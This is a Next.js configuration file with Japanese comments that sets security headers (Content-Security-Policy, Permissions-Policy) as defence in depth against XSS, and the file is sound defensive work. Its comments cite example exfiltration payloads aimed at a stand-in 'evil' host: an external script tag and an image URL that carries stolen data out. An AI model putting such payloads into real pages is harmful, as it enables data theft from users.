import type { NextConfig } from "next";

const isDev = process.env.NODE_ENV !== 'production';

// Content-Security-Policy（L1 対策）
//
// 多層防御。現時点で XSS は見つかっていないが、万一出たときに「外部へ持ち出す」経路を塞ぐ。
//
// script-src に 'unsafe-inline' が必要な理由：
//   Next.js App Router は hydration 用のデータを <script> インラインで埋め込む。これを
//   nonce 方式で厳格化することは可能だが、全ページが動的レンダリングに切り替わり、
//   さらに認証ゲートである proxy.ts に手を入れる必要がある。XSS が未検出の現状で
//   認証周りを触るリスクの方が大きいと判断し、インラインは許可している。
//   **したがってこの CSP はインライン XSS の「実行」自体は防げない。**
//   防げるのは以下のとおり、実行されたあとの被害拡大：
//     - script-src 'self' : 外部スクリプトの読み込み（<script src="https://evil/">）
//     - connect-src 'self': fetch/XHR での外部送信（盗んだデータの持ち出し）
//     - img-src           : <img src="https://evil/?data=..."> での持ち出し
//     - form-action 'self': フォームの外部 POST
//     - base-uri 'self'   : <base> 差し替えによる相対URLの乗っ取り
//     - object-src 'none' : プラグイン経由の実行
//     - frame-ancestors   : 他サイトへの埋め込み（X-Frame-Options の後継）
//
// フォントは next/font/google がビルド時に自己ホストするため 'self' で足りる（外部不要）。
// 開発時のみ 'unsafe-eval' を許可する（React Fast Refresh が必要とするため）。
const csp = [
  "default-src 'self'",
  `script-src 'self' 'unsafe-inline'${isDev ? " 'unsafe-eval'" : ''}`,
  "style-src 'self' 'unsafe-inline'",
  "img-src 'self' data: blob:",
  "font-src 'self'",
  "connect-src 'self'",
  "frame-ancestors 'none'",
  "base-uri 'self'",
  "form-action 'self'",
  "object-src 'none'",
].join('; ');

const nextConfig: NextConfig = {
  // 既定で付く `X-Powered-By: Next.js` を止める。攻撃者に「どのフレームワークの、
  // どの系統の脆弱性を試せばよいか」を無料で教える必要はない。
  poweredByHeader: false,
  async headers() {
    return [
      {
        source: '/:path*',
        headers: [
          { key: 'Content-Security-Policy', value: csp },
          // 使っていないブラウザ機能は明示的に閉じておく。万一XSSが成立しても、
          // カメラ・マイク・位置情報の取得までは到達させない。
          { key: 'Permissions-Policy', value: 'camera=(), microphone=(), geolocation=(), payment=(), usb=()' },
        ],
      },
    ];
  },
};

export default nextConfig;
